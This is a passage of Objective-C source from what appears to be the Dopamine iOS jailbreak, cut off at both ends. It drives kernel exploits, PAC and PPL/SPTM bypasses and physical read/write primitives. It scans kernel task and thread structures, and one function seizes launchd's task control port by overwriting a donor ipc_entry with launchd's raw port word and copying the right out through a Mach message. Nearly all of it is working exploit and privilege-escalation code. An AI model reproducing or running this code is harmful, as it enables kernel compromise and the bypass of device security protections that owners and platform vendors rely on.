    memcpy(&q1d8, threadBytes + 0x1d8, 8);
    TerminusProgress([NSString stringWithFormat:@"APP diag thread read_ok=%d flavor_hits=%d match_hits=%d upcb_off=0x%x q100=0x%llx q110=0x%llx q150=0x%llx q1b8=0x%llx q1d0=0x%llx q1d8=0x%llx",
        threadReadOK, flavorHits, matchHits, upcbOff, q100, q110, q150, q1b8, q1d0, q1d8]);

    // 5. Shared region slide offset in struct task, then launchd threads.
    uint64_t selfSlide = 0;
    BOOL haveSlide = TerminusSharedCacheSlide(&selfSlide);
    uint8_t *selfTaskBytes = calloc(1, 0x800);
    uint8_t *launchdTaskBytes = calloc(1, 0x800);
    BOOL selfTaskRead = (kreadbuf(selfTask, selfTaskBytes, 0x800) == 0);
    BOOL launchdTaskRead = (kreadbuf(launchdTask, launchdTaskBytes, 0x800) == 0);
    uint32_t slideOff = 0;
    int slideHits = 0;
    if (haveSlide && selfSlide && selfTaskRead) {
        for (uint32_t off = 0; off + 8 <= 0x800; off += 8) {
            uint64_t v = 0;
            memcpy(&v, selfTaskBytes + off, 8);
            if (v == selfSlide) { slideHits++; if (!slideOff) slideOff = off; }
        }
    }
    uint64_t launchdSlide = 0;
    if (slideOff && launchdTaskRead) memcpy(&launchdSlide, launchdTaskBytes + slideOff, 8);
    TerminusProgress([NSString stringWithFormat:@"APP diag slide self=0x%llx have=%d off=0x%x hits=%d launchd=0x%llx",
        selfSlide, haveSlide, slideOff, slideHits, launchdSlide]);

    uint64_t lHead = launchdTask + koffsetof(task, threads);
    uint64_t lCur = TerminusReadPtr(lHead);
    uint64_t launchdSpace = kread_ptr(launchdTask + koffsetof(task, itk_space));
    mach_port_t ourBootstrap = MACH_PORT_NULL;
    task_get_bootstrap_port(mach_task_self(), &ourBootstrap);
    uint64_t ourBootstrapField = ourBootstrap ? task_get_ipc_port_table_entry(selfTask, ourBootstrap) : 0;
    uint64_t ourBootstrapPort = ourBootstrapField ? kread_ptr(ourBootstrapField + koffsetof(ipc_entry, object)) : 0;
    TerminusProgress([NSString stringWithFormat:@"APP diag bootstrap name=0x%x port=0x%llx launchd_space=0x%llx", ourBootstrap, ourBootstrapPort, launchdSpace]);

    int lCount = 0, lStates = 0;
    while (lCount < 12 && lCur && lCur != lHead && TerminusKernelPointer(lCur)) {
        uint64_t kt = (tttOff && lCur > tttOff) ? lCur - tttOff : 0;
        lCount++;
        TerminusSavedState64 ss;
        memset(&ss, 0, sizeof(ss));
        BOOL ok = NO;
        uint64_t lSavedRaw = 0;
        if (kt && upcbOff && TerminusCheckedRead(kt + upcbOff, &lSavedRaw, 8)) {
            uint64_t lSaved = UNSIGN_PTR(lSavedRaw);
            uint32_t flavor = 0;
            if (TerminusHeapPointer(lSaved) && TerminusCheckedRead(lSaved, &flavor, 4) && (flavor & 0xffff) == 0x15) {
                lStates++;
                ok = TerminusCheckedRead(lSaved, &ss, sizeof(ss));
            }
        }
        if (ok) {
            uint64_t localPC = 0;
            const char *pcName = "?";
            if (launchdSlide && selfSlide) {
                localPC = ss.pc - launchdSlide + selfSlide;
                Dl_info di;
                memset(&di, 0, sizeof(di));
                if (dladdr((const void *)(uintptr_t)localPC, &di) && di.dli_sname) pcName = di.dli_sname;
            }
            uint64_t lPort = 0;
            if (launchdSpace && ss.x[4] && ss.x[4] < 0x10000) {
                uint64_t e = ipc_entry_lookup(launchdSpace, (mach_port_name_t)ss.x[4]);
                uint64_t raw = 0;
                if (e && TerminusCheckedRead(e, &raw, 8)) lPort = UNSIGN_PTR(raw);
            }
            uint64_t lRop = 0, lJop = 0;
            if (kt) {
                TerminusCheckedRead(kt + 0x1d0, &lRop, 8);
                TerminusCheckedRead(kt + 0x1d8, &lJop, 8);
            }
            TerminusProgress([NSString stringWithFormat:@"APP diag lthread n=%d kt=0x%llx saved=0x%llx pc=0x%llx lpc=0x%llx sym=%s sp=0x%llx lr=0x%llx x0=0x%llx x4=0x%llx port=0x%llx sameboot=%d rop=0x%llx jop=0x%llx hash=0x%llx",
                lCount, kt, UNSIGN_PTR(lSavedRaw), ss.pc, localPC, pcName, ss.sp, ss.lr, ss.x[0], ss.x[4], lPort, (lPort && lPort == ourBootstrapPort), lRop, lJop, ss.jophash]);
        } else {
            TerminusProgress([NSString stringWithFormat:@"APP diag lthread n=%d entry=0x%llx kt=0x%llx no_state=1", lCount, lCur, kt]);
        }
        uint64_t nextRaw = 0;
        if (!TerminusCheckedRead(lCur, &nextRaw, 8)) break;
        lCur = UNSIGN_PTR(nextRaw);
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag launchd count=%d states=%d", lCount, lStates]);

    // 6. Wake helper and clean up.
    mach_msg_header_t wake;
    memset(&wake, 0, sizeof(wake));
    wake.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    wake.msgh_size = (mach_msg_size_t)sizeof(wake);
    wake.msgh_remote_port = rcvPort;
    wake.msgh_id = 0x44494147;
    mach_msg(&wake, MACH_SEND_MSG, (mach_msg_size_t)sizeof(wake), 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (createRC == 0) pthread_join(helperThread, NULL);
    if (helperPort) mach_port_deallocate(mach_task_self(), helperPort);
    if (rcvPort) mach_port_destroy(mach_task_self(), rcvPort);
    free(threadBytes);
    free(selfTaskBytes);
    free(launchdTaskBytes);
    free(ctx);
    TerminusProgress(@"APP diag end");
}

// Writable-only route to launchd's task control port (same idea as the Duo
// demo task entry bridge): the task struct stores the raw (signed) control
// port word, and our own ipc_entry stores the same raw word for
// mach_task_self(). Find that field offset in our task, read launchd's raw
// word at the same offset, put it into a donor ipc_entry, copy the right out
// through a Mach message (kernel creates a real send right), then restore the
// donor entry. No read-only object is written.
static TerminusPortBridgeInfo TerminusBridgeLaunchdTaskPort(uint64_t selfTask, uint64_t launchdTask)
{
    TerminusPortBridgeInfo info;
    memset(&info, 0, sizeof(info));
    info.pid = -1;
    mach_port_t queue = MACH_PORT_NULL;
    mach_port_t donor = MACH_PORT_NULL;
    BOOL donorRestored = YES;
    uint8_t *taskBytes = NULL;

    if (!selfTask || !launchdTask) { info.stage = 1; goto done; }

    info.selfField = task_get_ipc_port_table_entry(selfTask, mach_task_self());
    if (!info.selfField) { info.stage = 2; goto done; }
    info.selfRaw = kread64(info.selfField + koffsetof(ipc_entry, object));
    info.selfBits = kread32(info.selfField + 8);
    if (!info.selfRaw || !(info.selfBits & 0x10000)) { info.stage = 3; goto done; }

    taskBytes = malloc(0x680);
    if (!taskBytes) { info.stage = 4; goto done; }
    memset(taskBytes, 0, 0x680);
    if (kreadbuf(selfTask, taskBytes, 0x680) != 0) { info.stage = 4; goto done; }
    for (uint32_t off = 0; off + 8 <= 0x680; off += 8) {
        uint64_t word = 0;
        memcpy(&word, taskBytes + off, sizeof(word));
        if (word == info.selfRaw) {
            info.rawHits++;
            if (!info.slotOffset) info.slotOffset = off;
        }
    }
    if (!info.slotOffset) { info.stage = 5; goto done; }

    info.targetRaw = kread64(launchdTask + info.slotOffset);
    info.targetPtr = UNSIGN_PTR(info.targetRaw);
    if (TerminusKernelPointer(info.targetPtr) &&
        kreadbuf(info.targetPtr, &info.targetWord, sizeof(info.targetWord)) == 0 &&
        (info.targetWord & 0xff) == 17 &&
        kreadbuf(info.targetPtr + koffsetof(ipc_port, kobject), &info.targetKobject, sizeof(info.targetKobject)) == 0 &&
        UNSIGN_PTR(info.targetKobject) == launchdTask) {
        info.targetOK = 1;
    }
    if (!info.targetOK) { info.stage = 6; goto done; }

    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &queue);
    if (kr != KERN_SUCCESS) { info.stage = 7; info.kr = kr; goto done; }
    kr = mach_port_insert_right(mach_task_self(), queue, queue, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) { info.stage = 8; info.kr = kr; goto done; }
    kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &donor);
    if (kr != KERN_SUCCESS) { info.stage = 9; info.kr = kr; goto done; }
    kr = mach_port_insert_right(mach_task_self(), donor, donor, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) { info.stage = 10; info.kr = kr; goto done; }

    info.donorField = task_get_ipc_port_table_entry(selfTask, donor);
    if (!info.donorField) { info.stage = 11; goto done; }
    info.donorRaw = kread64(info.donorField + koffsetof(ipc_entry, object));
    info.donorBits = kread32(info.donorField + 8);
    if (!info.donorRaw || !(info.donorBits & 0x10000) || info.donorRaw == info.targetRaw) { info.stage = 12; goto done; }

    info.writeStatus = kwrite64(info.donorField + koffsetof(ipc_entry, object), info.targetRaw);
    if (info.writeStatus != 0) { info.stage = 13; goto done; }
    donorRestored = NO;

    TerminusPortBridgeMessage message;
    memset(&message, 0, sizeof(message));
    message.head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0) | MACH_MSGH_BITS_COMPLEX;
    message.head.msgh_size = (mach_msg_size_t)sizeof(message);
    message.head.msgh_remote_port = queue;
    message.head.msgh_id = 0x47525659;
    message.body.msgh_descriptor_count = 1;
    message.port.name = donor;
    message.port.disposition = MACH_MSG_TYPE_COPY_SEND;
    message.port.type = MACH_MSG_PORT_DESCRIPTOR;
    message.cookie = 0x5441534b42524944ULL;
    info.sendKR = mach_msg(&message.head, MACH_SEND_MSG, (mach_msg_size_t)sizeof(message), 0,
                           MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    info.restoreStatus = kwrite64(info.donorField + koffsetof(ipc_entry, object), info.donorRaw);
    if (info.restoreStatus == 0) donorRestored = YES;
    if (info.sendKR != KERN_SUCCESS) { info.stage = 14; goto done; }
    if (info.restoreStatus != 0) { info.stage = 15; goto done; }

    TerminusPortBridgeMessage received;
    memset(&received, 0, sizeof(received));
    info.recvKR = mach_msg(&received.head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                           (mach_msg_size_t)sizeof(received), queue, 2000, MACH_PORT_NULL);
    if (info.recvKR != KERN_SUCCESS) { info.stage = 16; goto done; }
    if (received.body.msgh_descriptor_count != 1 || received.port.type != MACH_MSG_PORT_DESCRIPTOR ||
        !MACH_PORT_VALID(received.port.name)) {
        info.stage = 17;
        goto done;
    }
    info.acquired = received.port.name;

    info.pidKR = pid_for_task(info.acquired, &info.pid);
    task_basic_info_64_data_t basic;
    memset(&basic, 0, sizeof(basic));
    mach_msg_type_number_t basicCount = TASK_BASIC_INFO_64_COUNT;
    info.basicKR = task_info(info.acquired, TASK_BASIC_INFO_64, (task_info_t)&basic, &basicCount);
    mach_port_t *ports = NULL;
    mach_msg_type_number_t portCount = 0;
    info.lookupKR = mach_ports_lookup(info.acquired, &ports, &portCount);
    if (info.lookupKR == KERN_SUCCESS) {
        info.lookupCount = portCount;
        if (portCount > 2) info.slot2 = ports[2];
        for (mach_msg_type_number_t i = 0; i < portCount; i++) {
            if (MACH_PORT_VALID(ports[i])) mach_port_deallocate(mach_task_self(), ports[i]);
        }
        vm_deallocate(mach_task_self(), (vm_address_t)ports, portCount * sizeof(mach_port_t));
    }
    if (info.pidKR == KERN_SUCCESS && info.pid == 1 && info.basicKR == KERN_SUCCESS) {
        info.port = info.acquired;
        info.acquired = MACH_PORT_NULL;
        info.stage = 0;
    } else {
        info.stage = 18;
    }

done:
    if (queue != MACH_PORT_NULL) mach_port_destroy(mach_task_self(), queue);
    if (info.acquired != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), info.acquired);
    if (donor != MACH_PORT_NULL && donorRestored) mach_port_destroy(mach_task_self(), donor);
    if (taskBytes) free(taskBytes);
    return info;
}

#import "DOTerminusRemoteCall.h"

@implementation DOJailbreaker

- (int)acquireAppBulkSession
{
    if (![[DOEnvironmentManager sharedManager] isTerminusDirectMode]) return 0;
    if (self.appBulkSessionActive) return 0;

    // Only one process can safely own the kernel bulk session. Once launchd has
    // its Terminus session, ask it to release the session before the app opens
    // one.
    if ([[DOEnvironmentManager sharedManager] isJailbroken]) {
        int pauseResult = -1;
        for (int attempt = 0; attempt < 20 && pauseResult == -1; attempt++) {
            pauseResult = jbclient_dopamine_terminus_bulk_pause();
            if (pauseResult == -1) usleep(100 * 1000);
        }
        if (pauseResult == 0) {
            self.appPausedLaunchdBulk = YES;
        }
        else {
            NSLog(@"[Terminus] launchd failed to release its bulk session (%d)", pauseResult);
            return -1;
        }
    }

    BOOL firstAppSession = !gTerminusBulkSessionVerified;
    uint64_t sealedPhysSize = 0;
    uint64_t physSizeSymbol = ksymbol(gPhysSize);
    if (firstAppSession && physSizeSymbol) {
        TerminusCheckedRead(physSizeSymbol, &sealedPhysSize, sizeof(sealedPhysSize));
    }

    int status = terminus_begin_bulk_session();
    if (status != 0) {
        NSLog(@"[Terminus] bulk session begin failed (%d): %s", status, terminus_last_error());
        if (self.appPausedLaunchdBulk) {
            jbclient_dopamine_terminus_bulk_resume();
            self.appPausedLaunchdBulk = NO;
        }
        return status;
    }
    self.appBulkSessionActive = YES;
    TerminusProgress(firstAppSession ? @"APP bulk session open" :
                                      @"APP bulk session open (reuse)");

    if (firstAppSession) {
        // Prove that the fast cache returns real kernel memory before any
        // kernel write uses it. A frozen cache on an unvalidated profile can
        // return stale bytes, which would turn kernel writes into garbage
        // targets.
        TerminusProgress(@"APP selftest begin");
        uint64_t bulkPhysSize = 0;
        uint64_t firstProc = 0;
        uint32_t firstPid = 0;
        uint32_t selfPid = 0;
        uint64_t allproc = ksymbol(allproc);
        BOOL physSizeOK = physSizeSymbol != 0 &&
            TerminusCheckedRead(physSizeSymbol, &bulkPhysSize, sizeof(bulkPhysSize)) &&
            bulkPhysSize != 0 && (sealedPhysSize == 0 || bulkPhysSize == sealedPhysSize);
        TerminusProgress([NSString stringWithFormat:
            @"APP selftest gPhysSize ok=%d sealed=0x%llx bulk=0x%llx",
            physSizeOK, sealedPhysSize, bulkPhysSize]);
        if (allproc) TerminusCheckedRead(allproc, &firstProc, sizeof(firstProc));
        firstProc = UNSIGN_PTR(firstProc);
        TerminusProgress([NSString stringWithFormat:
            @"APP selftest allproc=0x%llx first=0x%llx", allproc, firstProc]);
        if (firstProc) TerminusCheckedRead(firstProc + koffsetof(proc, pid), &firstPid, sizeof(firstPid));
        TerminusProgress([NSString stringWithFormat:
            @"APP selftest first pid=%u", firstPid]);
        TerminusProgress(@"APP selftest proc_self begin");
        uint64_t selfProc = proc_self();
        TerminusProgress([NSString stringWithFormat:
            @"APP selftest proc_self done self=0x%llx", selfProc]);
        if (selfProc) TerminusCheckedRead(selfProc + koffsetof(proc, pid), &selfPid, sizeof(selfPid));
        TerminusProgress([NSString stringWithFormat:
            @"APP selftest self pid=%u/%d", selfPid, getpid()]);
        BOOL sessionOK = physSizeOK && firstProc != 0 && firstPid > 1 && firstPid < 1000000 &&
            selfProc != 0 && selfPid == (uint32_t)getpid();
        NSString *checkLog = [NSString stringWithFormat:
            @"Terminus: fast session check ok=%d phys=0x%llx/0x%llx first=0x%llx pid=%u self=0x%llx pid=%u/%d",
            sessionOK, sealedPhysSize, bulkPhysSize, firstProc, firstPid,
            selfProc, selfPid, getpid()];
        NSLog(@"[Terminus] %@", checkLog);
        [[DOUIManager sharedInstance] sendLog:checkLog debug:NO];
        if (!sessionOK) {
            TerminusProgress(@"APP selftest FAILED, ending session");
            int endStatus = terminus_end_bulk_session();
            TerminusProgress([NSString stringWithFormat:
                @"APP selftest session ended status=%d", endStatus]);
            self.appBulkSessionActive = NO;
            if (self.appPausedLaunchdBulk) {
                jbclient_dopamine_terminus_bulk_resume();
                self.appPausedLaunchdBulk = NO;
            }
            NSString *message = [NSString stringWithFormat:
                @"Terminus fast session self-test failed (phys=0x%llx/0x%llx first=0x%llx pid=%u self=0x%llx pid=%u end=%d)",
                sealedPhysSize, bulkPhysSize, firstProc, firstPid, selfProc, selfPid, endStatus];
            NSLog(@"[Terminus] %@", message);
            [[DOUIManager sharedInstance] sendLog:message debug:NO];
            return -98;
        }
        gTerminusBulkSessionVerified = YES;
        TerminusProgress(@"APP selftest PASS");
    }
    return 0;
}

- (void)releaseAppBulkSessionAndResumeLaunchd
{
    if (![[DOEnvironmentManager sharedManager] isTerminusDirectMode]) return;
    if (self.appBulkSessionActive) {
        TerminusProgress(@"APP bulk session end begin");
        int endStatus = terminus_end_bulk_session();
        TerminusProgress([NSString stringWithFormat:
            @"APP bulk session end status=%d", endStatus]);
        self.appBulkSessionActive = NO;
        if (endStatus != 0) {
            NSLog(@"[Terminus] bulk session end failed (%d): %s", endStatus, terminus_last_error());
            [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:@"Terminus fast session restore failed (%d)", endStatus] debug:NO];
            // Do not open a new launchd session on top of a failed restore.
            self.appPausedLaunchdBulk = NO;
        }
    }
    if (self.appPausedLaunchdBulk) {
        int resumeResult = jbclient_dopamine_terminus_bulk_resume();
        if (resumeResult != 0) {
            NSLog(@"[Terminus] failed to resume launchd bulk session (%d)", resumeResult);
            [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:@"Terminus fast session unavailable for launchd (%d)", resumeResult] debug:NO];
        }
        self.appPausedLaunchdBulk = NO;
    }
}

- (NSError *)gatherSystemInformation
{
    NSString *kernelPath = [[DOEnvironmentManager sharedManager] accessibleKernelPath];
    if (!kernelPath) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedToFindKernel userInfo:@{NSLocalizedDescriptionKey:@"Failed to find kernelcache. Ensure your device is properly connected to the internet. If it still does not work, try installing Dopamine via TrollStore instead."}];
    NSLog(@"Kernel at %@", kernelPath);

    NSString *sptmPath = [[DOEnvironmentManager sharedManager] accessibleSPTMPath];
    if (sptmPath) {
        NSLog(@"SPTM at %@", sptmPath);
    }
    NSString *txmPath = [[DOEnvironmentManager sharedManager] accessibleTXMPath];
    if (txmPath) {
        NSLog(@"TXM at %@", txmPath);
    }
    
    [[DOUIManager sharedInstance] sendLog:DOLocalizedString(@"Patchfinding") debug:NO];
    
    int r = xpf_start_with_kernel_path(kernelPath.fileSystemRepresentation, sptmPath ? sptmPath.fileSystemRepresentation : NULL, txmPath ? txmPath.fileSystemRepresentation : NULL);
    if (r == 0) {
        char *sets[] = {
            "translation",
            "trustcache",
            "sandbox",
            "physmap",
            "struct",
            "physrw",
            "IOSurface",
            NULL,
            NULL,
            NULL,
            NULL,
            NULL,
        };

        uint32_t idx = 0;
        while(sets[++idx]);

        if (xpf_set_is_supported("devmode")) {
            sets[idx++] = "devmode"; 
        }
        if (xpf_set_is_supported("badRecovery")) {
            sets[idx++] = "badRecovery"; 
        }
        if (xpf_set_is_supported("arm64kcall")) {
            sets[idx++] = "arm64kcall"; 
        }
        if (xpf_set_is_supported("perfkrw")) {
            sets[idx++] = "perfkrw";
        }

        _systemInfoXdict = xpf_construct_offset_dictionary((const char **)sets);
        if (_systemInfoXdict) {
            xpc_dictionary_set_uint64(_systemInfoXdict, "kernelConstant.staticBase", gXPF.kernelBase);
            if (gXPF.sptm) {
                xpc_dictionary_set_uint64(_systemInfoXdict, "kernelConstant.staticSptmBase", gXPF.sptmBase);
            }
            if (gXPF.txm) {
                xpc_dictionary_set_uint64(_systemInfoXdict, "kernelConstant.staticTxmBase", gXPF.txmBase);
            }
            printf("System Info:\n");
            xpc_dictionary_apply(_systemInfoXdict, ^bool(const char *key, xpc_object_t value) {
                if (xpc_get_type(value) == XPC_TYPE_UINT64) {
                    printf("0x%016llx <- %s\n", xpc_uint64_get_value(value), key);
                }
                return true;
            });
        }
        if (!_systemInfoXdict) {
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedKernelPatchfinding userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"XPF failed with error: (%s)", xpf_get_error()]}];
        }
        xpf_stop();
    }
    else {
        NSError *error = [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedKernelPatchfinding userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"XPF start failed with error: (%s)", xpf_get_error()]}];
        xpf_stop();
        return error;
    }
    
    jbinfo_initialize_dynamic_offsets(_systemInfoXdict);
    jbinfo_initialize_hardcoded_offsets();

    // Stash app identifier into jailbreakInfo
    // This will later allow launchdhook to figure out which process is the dopamine app
    if ([NSBundle mainBundle].bundleIdentifier) {
        gSystemInfo.jailbreakInfo.appIdentifier = strdup([NSBundle mainBundle].bundleIdentifier.UTF8String);
    }

    _systemInfoXdict = jbinfo_get_serialized();
    
    if (_systemInfoXdict) {
        printf("System Info libjailbreak:\n");
        xpc_dictionary_apply(_systemInfoXdict, ^bool(const char *key, xpc_object_t value) {
            if (xpc_get_type(value) == XPC_TYPE_UINT64) {
                if (xpc_uint64_get_value(value)) {
                    printf("0x%016llx <- %s\n", xpc_uint64_get_value(value), key);
                }
            }
            return true;
        });
    }
    
    return nil;
}

- (NSError *)doExploitation
{
    DOExploit *kernelExploit = [DOExploitManager sharedManager].selectedKernelExploit;
    DOExploit *pacBypass     = [DOExploitManager sharedManager].selectedPACBypass;
    DOExploit *pplBypass     = [DOExploitManager sharedManager].selectedPPLBypass;

    if (!kernelExploit) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"Kernel exploit is required but we did not find any"}];
    }
    if (!pacBypass && [DOEnvironmentManager sharedManager].isPACBypassRequired) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"PAC bypass is required but we did not find any"}];
    }
    if (!pplBypass && [DOEnvironmentManager sharedManager].isPPLBypassRequired) {
        if ([DOEnvironmentManager sharedManager].isSPTM) {
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"SPTM bypass is required but we did not find any"}];
        }
        else {
            return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"PPL bypass is required but we did not find any"}];
        }
    }
    
    [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:DOLocalizedString(@"Exploiting Kernel (%@)"), kernelExploit.name] debug:NO];
    if ([kernelExploit load] != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLoadingExploit userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to load kernel exploit: %s", dlerror()]}];
    if ([kernelExploit run] != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"Failed to exploit kernel"}];
    
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        // Terminus cannot build a physical R/W primitive on SPTM devices.
        // Instead, launchd initializes Terminus itself using the slide below.
        gSystemInfo.jailbreakInfo.usesTerminusDirect = 1;
        // Open the fast bulk session in the exploit's Terminus framework now,
        // so boot constants and translation setup do not use sealed reads.
        int bulkStatus = [self acquireAppBulkSession];
        if (bulkStatus != 0) {
            NSString *message = [NSString stringWithFormat:@"Terminus fast session unavailable (%d): %s", bulkStatus, terminus_last_error()];
            NSLog(@"[Terminus] %@", message);
            [[DOUIManager sharedInstance] sendLog:message debug:NO];
        }
    }

    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        TerminusProgress(@"APP boot constants begin");
    }
    jbinfo_initialize_boot_constants();
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        TerminusProgress(@"APP boot constants done");
        TerminusProgress(@"APP translation init begin");
    }
    libjailbreak_translation_init();
    libjailbreak_IOSurface_primitives_init();
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        TerminusProgress(@"APP translation init done");
    }
    
    if (pacBypass) {
        [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:DOLocalizedString(@"Bypassing PAC (%@)"), pacBypass.name] debug:NO];
        if ([pacBypass load] != 0) {[kernelExploit cleanup]; return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLoadingExploit userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to load PAC bypass: %s", dlerror()]}];};
        if ([pacBypass run] != 0) {[kernelExploit cleanup]; return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"Failed to bypass PAC"}];}
        // At this point we presume the PAC bypass has given us stable kcall primitives
        gSystemInfo.jailbreakInfo.usesPACBypass = true;
    }

    if ([[DOEnvironmentManager sharedManager] isPPLBypassRequired]) {
        if ([DOEnvironmentManager sharedManager].isSPTM) {
            [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:DOLocalizedString(@"Bypassing SPTM (%@)"), pplBypass.name] debug:NO];
        }
        else {
            [[DOUIManager sharedInstance] sendLog:[NSString stringWithFormat:DOLocalizedString(@"Bypassing PPL (%@)"), pplBypass.name] debug:NO];
        }

        if ([pplBypass load] != 0) {[pacBypass cleanup]; [kernelExploit cleanup]; return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedLoadingExploit userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to load PPL bypass: %s", dlerror()]}];};
        if ([pplBypass run] != 0) {[pacBypass cleanup]; [kernelExploit cleanup]; return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedExploitation userInfo:@{NSLocalizedDescriptionKey:@"Failed to bypass PPL"}];}
        // At this point we presume the PPL bypass gave us unrestricted phys write primitives
    }
    
    if (![DOEnvironmentManager sharedManager].isArm64e) {
        arm64_kcall_init();
    }

    return nil;
}

- (NSError *)buildPhysRWPrimitive
{
    if ([[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        // launchd gets direct kread/kwrite from its own Terminus session.
        // Use the fast acknowledged session in the app while it owns the
        // kernel bulk cache during exploitation and userland setup.
        int bulkStatus = [self acquireAppBulkSession];
        if (bulkStatus != 0) {
            NSString *message = [NSString stringWithFormat:@"Terminus fast session unavailable (%d): %s", bulkStatus, terminus_last_error()];
            NSLog(@"[Terminus] %@", message);
            [[DOUIManager sharedInstance] sendLog:message debug:NO];
        }
        return nil;
    }

    int r = -1;
    if (device_supports_physrw_pte()) {
        r = libjailbreak_physrw_pte_init(false, 0);
    }
    else {
        r = libjailbreak_physrw_init(false);
    }
    if (r != 0) {
        return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedBuildingPhysRW userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to build phys r/w primitive: %d", r]}];
    }
    return nil;
}

- (NSError *)cleanUpExploits
{
    int r = [[DOExploitManager sharedManager] cleanUpExploits];
    if (r != 0) return [NSError errorWithDomain:JBErrorDomain code:JBErrorCodeFailedCleanup userInfo:@{NSLocalizedDescriptionKey:[NSString stringWithFormat:@"Failed to cleanup exploits: %d", r]}];
    if (![[DOEnvironmentManager sharedManager] isTerminusDirectMode]) {
        IOSurface_map_cleanup();
    }
    return nil;
}

// On iOS 27 (SPTM + SPRR) the fields that decide uid, sandbox and platform
// status are in read-only zones:
//   - proc_ro is read-only and holds p_csflags and the p_ucred pointer;
//   - struct ucred is read-only and holds uid/gid and the MAC label pointer;
//   - the sandbox profile sits inside that read-only MAC label;
//   - thread_ro is read-only and holds tro_cred; vfs_context_current() is
//     current_thread_ro() itself, so VFS and sandbox checks read it directly.
// Readers re-check the zone and the backreferences, so a pointer swap also
// panics, and a store into a read-only zone is refused by SPRR (panic).
// The writable copies (proc.p_uid, proc.p_gid, proc.p_suid, proc.p_flag,
// ...) exist, but no authorization check reads them.
// Therefore this function does no kernel write at all. It reads and checks
// the objects, logs them with launchd's credential for reference, and
// returns an explicit error instead of issuing a store that would panic.
- (NSError *)elevatePrivilegesWritableOnly
{
    NSTimeInterval elevateStart = NSProcessInfo.processInfo.systemUptime;
    TerminusProgress(@"APP elevate begin");
    TerminusProgress(@"APP elevate mode=writable-only");

    uint64_t proc = proc_self();
    uint64_t procRo = 0;
    uint64_t ucred = 0;
    uint64_t label = 0;
    uint32_t procPid = 0;
    uint32_t uid = 0;
    uint32_t csflags = 0;
    uint32_t statusFlags = 0;

    BOOL hasProcRo = gSystemInfo.kernelStruct.proc_ro.exists && koffsetof(proc, proc_ro) != 0;
    BOOL readPid = proc && TerminusCheckedRead(proc + koffsetof(proc, pid), &procPid, sizeof(procPid));
    BOOL readProcRo = hasProcRo && TerminusCheckedRead(proc + koffsetof(proc, proc_ro), &procRo, sizeof(procRo)) && procRo != 0;
    BOOL readUcred = readProcRo && TerminusCheckedRead(procRo + koffsetof(proc_ro, ucred), &ucred, sizeof(ucred)) && ucred != 0;
    BOOL readCsflags = readProcRo && TerminusCheckedRead(procRo + koffsetof(proc_ro, csflags), &csflags, sizeof(csflags));
    BOOL readLabel = readUcred && TerminusCheckedRead(ucred + koffsetof(ucred, label), &label, sizeof(label));
    BOOL readUid = readUcred && TerminusCheckedRead(ucred + koffsetof(ucred, uid), &uid, sizeof(uid));
    csops(getpid(), CS_OPS_STATUS, &statusFlags, sizeof(statusFlags));
    BOOL sane = readPid && procPid == (uint32_t)getpid() && readCsflags && readLabel && readUid && uid == (uint32_t)getuid();

    NSString *audit = [NSString stringWithFormat:
        @"Terminus: elevate audit proc=0x%llx proc_ro=0x%llx ucred=0x%llx label=0x%llx csflags=0x%x status=0x%x uid=%u/%u pid=%u/%d ok=%d",
        proc, procRo, ucred, label, csflags, statusFlags, uid, getuid(), procPid, getpid(), sane];
    NSLog(@"[Terminus] %@", audit);
    [[DOUIManager sharedInstance] sendLog:audit debug:NO];
    TerminusProgress([NSString stringWithFormat:
